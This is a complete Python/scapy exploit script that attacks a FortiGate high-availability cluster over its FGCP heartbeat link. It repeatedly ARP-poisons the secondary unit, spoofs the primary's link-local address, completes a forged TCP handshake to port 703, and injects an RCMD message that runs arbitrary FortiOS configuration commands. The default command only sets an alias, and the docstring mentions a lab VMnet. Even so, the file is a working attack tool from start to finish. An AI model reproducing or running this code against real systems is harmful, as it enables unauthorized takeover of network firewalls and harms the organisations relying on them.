#!/usr/bin/env python3
"""
Run as root on Kali with eth1 on the HA VMnet:
    sudo python3 fgcp_direct.py "config system global
set alias RCMD_DIRECT
end
"""
import argparse
import random
import sys
import threading
import time

from scapy.all import (
    ARP, Ether, IP, TCP, Raw, conf, get_if_hwaddr, sendp, sniff,
)

IFACE = "eth1"
OUR_MAC = get_if_hwaddr(IFACE)
SEC_MAC = "00:0c:29:1d:f6:aa"
SEC_IP = "169.254.0.2"
PRIM_IP = "169.254.0.1"
SRC_IP = PRIM_IP
DST_IP = SEC_IP
FGCP = b"\x00\x00\x08\x00"
SPORT = random.randint(40000, 60000)

from rcmd_payload import build_cmdforha


def frm(pkt, dst=None):
    if dst is None:
        dst = SEC_MAC
    return Ether(src=OUR_MAC, dst=dst, type=0x8893) / Raw(FGCP) / pkt


def parse(p):
    raw = bytes(p)
    if len(raw) < 18 or raw[12:14] != b"\x88\x93":
        return None
    try:
        return IP(raw[18:])
    except Exception:
        return None


def send_tcp(flags, seq, ack, payload=b""):
    p = IP(src=SRC_IP, dst=DST_IP) / TCP(sport=SPORT, dport=703, flags=flags, seq=seq, ack=ack)
    if payload:
        p = p / Raw(payload)
    sendp(frm(p), iface=IFACE, verbose=False)


def wait(timeout=5):
    out = []

    def stop(p):
        ip = parse(p)
        if ip is not None and ip[IP].src == DST_IP and ip.haslayer(TCP) and ip[TCP].sport == 703:
            out.append(ip)
            return True
        return False

    sniff(iface=IFACE, timeout=timeout, stop_filter=stop, store=False)
    return out[0] if out else None


def main():
    global SRC_IP, DST_IP, SEC_MAC
    ap = argparse.ArgumentParser()
    ap.add_argument("cmd", nargs="?", default="config system global\nset alias RCMD_DIRECT\nend\n")
    ap.add_argument("--src-ip", default=SRC_IP)
    ap.add_argument("--dst-ip", default=DST_IP)
    ap.add_argument("--dst-mac", default=SEC_MAC)
    args = ap.parse_args()
    SRC_IP, DST_IP, SEC_MAC = args.src_ip, args.dst_ip, args.dst_mac
    cmd = args.cmd
    conf.iface = IFACE
    stop = threading.Event()
    arp = Ether(src=OUR_MAC, dst=SEC_MAC) / ARP(op=2, hwsrc=OUR_MAC, psrc=SRC_IP, hwdst=SEC_MAC, pdst=DST_IP)

    def poison():
        while not stop.is_set():
            sendp(arp, iface=IFACE, verbose=False)
            time.sleep(0.2)

    threading.Thread(target=poison, daemon=True).start()
    for _ in range(6):
        sendp(arp, iface=IFACE, verbose=False)
        time.sleep(0.08)
    isn = random.randint(1, 0x7FFFFFFF)
    print(f"[*] spoofing {SRC_IP} -> {OUR_MAC}; SYN to {DST_IP}:703 sport={SPORT}")
    send_tcp("S", isn, 0)
    p = wait()
    if not p or not (p[TCP].flags & 0x12) == 0x12:
        for _ in range(6):
            sendp(arp, iface=IFACE, verbose=False)
            time.sleep(0.08)
        send_tcp("S", isn, 0)
        p = wait()
    if not p or not (p[TCP].flags & 0x12) == 0x12:
        print("[-] no SYN-ACK from secondary")
        stop.set()
        return 1
    srv_seq = p[TCP].seq
    print(f"[+] SYN-ACK seq={srv_seq}")
    send_tcp("A", isn + 1, srv_seq + 1)

    inner = build_cmdforha(cmd.encode())
    msg = (0x0A).to_bytes(2, "little") + (24).to_bytes(2, "little") \
        + len(inner).to_bytes(4, "little") + inner
    print(f"[*] sending RCMD len={len(inner)} cmd={cmd!r}")
    send_tcp("PA", isn + 1, srv_seq + 1, msg)
    r = wait(timeout=4)
    if r:
        pl = bytes(r[TCP].payload)
        print(f"[+] reply {len(pl)} bytes {pl.hex()}")
    else:
        print("[-] no reply")
    stop.set()
    return 0


if __name__ == "__main__":
    sys.exit(main())
